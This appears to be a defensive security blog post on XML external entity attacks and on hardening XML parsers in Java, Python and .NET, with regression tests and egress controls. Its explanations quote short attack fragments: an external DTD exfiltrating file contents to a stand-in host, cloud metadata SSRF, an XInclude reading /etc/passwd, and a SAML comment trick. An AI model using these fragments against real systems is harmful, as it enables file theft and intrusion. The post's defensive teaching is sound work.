---
title: "PortSwigger Academy — Hardening XML Parsers Against XXE"
description: "How Document Type Definitions (DTDs) and external XML entities work in legacy parsers and how to disable external entity resolution across Java, Python, and .NET."
pubDate: "2023-04-05"
slug: "portswigger-xxe-xml-parser-hardening"
category: "Web"
series: "portswigger"
seriesOrder: 3
difficulty: "Intermediate"
tags: ["portswigger", "web", "xxe", "api-security", "burp-suite", "sql-injection"]
featured: false
comments: true
readingTime: 6
---

Most engineers think of XML as a verbose cousin of JSON—angle brackets carrying structured key-value trees. In reality, the XML 1.0 specification ships with a built-in macro preprocessor and URI fetcher that executes inside the parser long before a single line of application logic inspects the decoded object.

![Suisei Intro](/assets/images/bandit/suipad.gif)

---

## Inside the XML 1.0 DTD Preprocessor

Before an XML library hands elements to your business logic, it evaluates any **Document Type Definition (`<!DOCTYPE ...>`)** header in the stream. A DTD can define three distinct constructs:

- **General entities (`&name;`):** Text or external content macros expanded inside XML element bodies or attributes.
- **Parameter entities (`%name;`):** Macros expanded *inside* the DTD block itself—essential for conditional schemas, and also the mechanism behind blind out-of-band exfiltration when element output is never echoed back.
- **External `SYSTEM` / `PUBLIC` entities and `XInclude`:** Directives telling the parser to resolve a URI (`file:///...`, `http://...`, `https://...`) and splice the response directly into the document tree.

Because entity resolution happens inside the low-level parser phase, schema validators and route-level authorization checks run too late:

```text
Untrusted Bytes (HTTP body / SVG / .docx part)
   │
   ▼
[1. XML Lexer & DTD Preprocessor]  ◀── External URI fetch (SSRF / file read)
   │                                   & recursive entity expansion (DoS)
   ▼                                   execute HERE before app code sees anything!
[2. DOM / SAX / StAX Tree Builder]
   │
   ▼
[3. Application Schema & Validation]
```

---

## Blind XXE, Entity Bombs, and Hidden XML Entry Points

Even when an endpoint returns only a boolean status or generic validation error, an enabled DTD processor still leaks data or exhausts worker memory:

1. **Out-of-band (OOB) parameter entities:** Under XML 1.0's *PEs in Internal Subset* constraint, a parameter entity defined inside the document's inline `<!DOCTYPE>` cannot be referenced inside another entity declaration's replacement text. Attackers work around that restriction by loading a **remote external DTD subset** (`<!ENTITY % dtd SYSTEM "https://oast.example/ext.dtd"> %dtd;`). Inside the external DTD, the parser allows nesting `%file;` (`file:///etc/hostname`) into a dynamic `https://oast.example/?leak=%file;` request—exfiltrating local files or querying cloud instance metadata (`http://169.254.169.254/latest/meta-data/`) via SSRF without printing a single byte in the HTTP response.
2. **Error-based XXE:** When outbound HTTP egress is blocked by a firewall, an attacker's external DTD can still splice file contents into a nonexistent file path (`file:///nonexistent/%file;`). If the application surfaces parser exceptions in an HTTP 500 response, the file contents appear verbatim inside the `FileNotFoundException` stack trace.
3. **Billion Laughs (entity expansion DoS):** Nesting 9–10 levels of internal entity references expands a few hundred bytes of XML into gigabytes of RAM during tree construction—no `SYSTEM` URI required.
4. **Forgotten XML consumers:** Teams that standardize on JSON APIs still ship XML parsers in **SVG rasterizers** (`image/svg+xml`), **Office document importers** (`.docx`, `.xlsx`, `.pptx` are ZIP archives packed with `.xml` parts), **SAML 2.0 SSO assertions**, and **content-negotiated REST frameworks** where swapping `Content-Type: application/json` to `application/xml` routes the request through an unhardened XML deserializer.

Regex denylists scanning for `SYSTEM` or `<!DOCTYPE` fail reliably against UTF-16 BOM encoding, `PUBLIC` identifiers, external DTD subsets, or `<xi:include>` tags. The parser itself must refuse DTDs and external resolution.

---

## Locking Down Parsers Across Java, Python, and .NET

### Java (`DocumentBuilderFactory`, `SAXParserFactory`, `TransformerFactory`, & StAX)

Java's JAXP factories historically enabled DTDs by default. Lock down every factory explicitly—and audit `SAXParserFactory`, `XMLInputFactory` (StAX), `SchemaFactory`, and `TransformerFactory` (XSLT processors, where `ACCESS_EXTERNAL_DTD` and `ACCESS_EXTERNAL_STYLESHEET` must both be set to `""`) separately if your stack uses streaming or transformation pipelines. Even when using higher-level mappers like Jackson `XmlMapper` or JAXB `Unmarshaller`, confirm what underlying `XMLInputFactory` instance they receive—frameworks such as modern Spring Boot harden default beans, whereas manual `XMLInputFactory.newFactory()` calls inherit raw JDK defaults:

```java
import javax.xml.XMLConstants;
import javax.xml.parsers.DocumentBuilder;
import javax.xml.parsers.DocumentBuilderFactory;
import javax.xml.stream.XMLInputFactory;

public class SafeXmlFactories {
    public static DocumentBuilder createSafeDomBuilder() throws Exception {
        DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
        dbf.setFeature(XMLConstants.FEATURE_SECURE_PROCESSING, true);
        dbf.setFeature("http://apache.org/xml/features/disallow-doctype-decl", true);
        dbf.setFeature("http://xml.org/sax/features/external-general-entities", false);
        dbf.setFeature("http://xml.org/sax/features/external-parameter-entities", false);
        dbf.setFeature("http://apache.org/xml/features/nonvalidating/load-external-dtd", false);
        dbf.setXIncludeAware(false);
        dbf.setExpandEntityReferences(false);
        return dbf.newDocumentBuilder();
    }

    public static XMLInputFactory createSafeStaxFactory() {
        XMLInputFactory xif = XMLInputFactory.newFactory();
        xif.setProperty(XMLInputFactory.SUPPORT_DTD, false);
        xif.setProperty(XMLInputFactory.IS_SUPPORTING_EXTERNAL_ENTITIES, false);
        return xif;
    }
}
```

### Python (`defusedxml`) & .NET (`XmlReaderSettings`)

Python's stdlib `xml.etree.ElementTree` rejects external network entities by default, yet remains vulnerable to Billion Laughs entity expansion and DTD constructs; meanwhile `lxml` with `resolve_entities=True` can resolve local/external entities depending on configuration. Use `defusedxml` everywhere untrusted XML enters:

```python
import defusedxml.ElementTree as SafeET
from defusedxml.common import DefusedXmlException

def parse_order_xml(raw_xml: bytes) -> dict[str, str]:
    try:
        root = SafeET.fromstring(raw_xml, forbid_dtd=True, forbid_entities=True)
    except DefusedXmlException as exc:
        raise ValueError(f"Rejected unsafe XML payload: {exc}") from exc

    return {child.tag: (child.text or "").strip() for child in root}
```

In **.NET**, always instantiate `XmlReader` with `DtdProcessing.Prohibit`, set `XmlResolver = null` (critical for older .NET Framework targets where `XmlDocument` defaulted to a live `XmlUrlResolver`), and cap document size. If you must parse with `lxml` in Python for XSD schema validation rather than `defusedxml`, configure `XMLParser(resolve_entities=False, no_network=True, dtd_validation=False, load_dtd=False)` and keep `huge_tree=False` so `libxml2` never allocates unbounded node buffers:

```csharp
using System.Xml;

public static XmlReader CreateSafeXmlReader(Stream input)
{
    var settings = new XmlReaderSettings
    {
        DtdProcessing = DtdProcessing.Prohibit,
        XmlResolver = null,
        MaxCharactersFromEntities = 0,
        MaxCharactersInDocument = 1_048_576
    };
    return XmlReader.Create(input, settings);
}
```

---

## Subtle Edge Cases in Rasterizers, Office Imports, and XInclude

Hardening your primary API controller is only half the battle if secondary pipelines invoke native C libraries or older Java XML wrappers:

- **SVG uploads:** Rasterizing user-uploaded SVGs through outdated `librsvg`, `ImageMagick`, or `Batik` versions can trigger external `<image xlink:href="file://...">` or DTD entity lookups. Convert avatars inside an isolated sandbox with network egress disabled, or strip `<script>`, `<!DOCTYPE>`, and remote `href` attributes before rendering.
- **OOXML spreadsheets & docs:** Libraries like `Apache POI` and `openpyxl` inspect XML inside uploaded `.xlsx`/`.docx` ZIP files. Keep those dependencies patched and verify size/compression-ratio limits against zip bombs as well as DTD payloads.
- **SAML 2.0 assertions:** Identity providers sign SAML `Response` XML using `XMLDSig`. Always validate the assertion with DTDs disabled *before* canonicalizing (`C14N`) the signed subtree, and reject XML comments inside `<NameID>` elements so parser canonicalization differences cannot split identities like `admin<!--x-->@corp.example`.
- **XInclude (`xmlns:xi="http://www.w3.org/2001/XInclude"`):** Even without a `<!DOCTYPE>`, a parser with XInclude enabled evaluates `<xi:include href="file:///etc/passwd" parse="text"/>`, so `setXIncludeAware(false)` is mandatory in Java.

---

## Regression Testing, SAST, and Egress Isolation

Verify both your XML endpoint and any JSON endpoints (testing `Content-Type` switching) with `pytest` and `curl`:

```python
import pytest

def test_doctype_payload_is_rejected():
    payload = b'<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY x "1">]><root>&x;</root>'
    with pytest.raises(ValueError, match="Rejected unsafe XML payload"):
        parse_order_xml(payload)
```

```bash
# Confirm JSON endpoints reject switched Content-Type: application/xml with 415 Unsupported Media Type
curl -i -s -X POST https://api.example.local/v1/orders \
  -H "Content-Type: application/xml" \
  -d '<?xml version="1.0"?><!DOCTYPE x [<!ENTITY test "ok">]><order>&test;</order>'
```

Pair code-level regression tests with static checks (`semgrep scan --config p/xxe`) and cluster-level egress isolation. On AWS EC2 or EKS, enforce **IMDSv2** (`HttpTokens: required`) so even if a third-party native library makes a raw HTTP `GET` SSRF request, the metadata endpoint rejects it without a session token issued via `PUT`. Alongside IMDSv2, a Kubernetes `NetworkPolicy` denying egress from document-processing pods to `169.254.169.254/32` and internal RFC1918 ranges turns any hypothetical parser SSRF into a dead end:

```yaml
apiVersion: networking.k8s.io/v1
kind: NetworkPolicy
metadata:
  name: deny-xml-worker-egress
spec:
  podSelector:
    matchLabels:
      app: doc-parser
  policyTypes: [Egress]
  egress: []
```

---

Keep your parsers locked down and egress tight — **Otsumachi!!** 💙☄️✨

![Otsumachi](/assets/wah.gif)
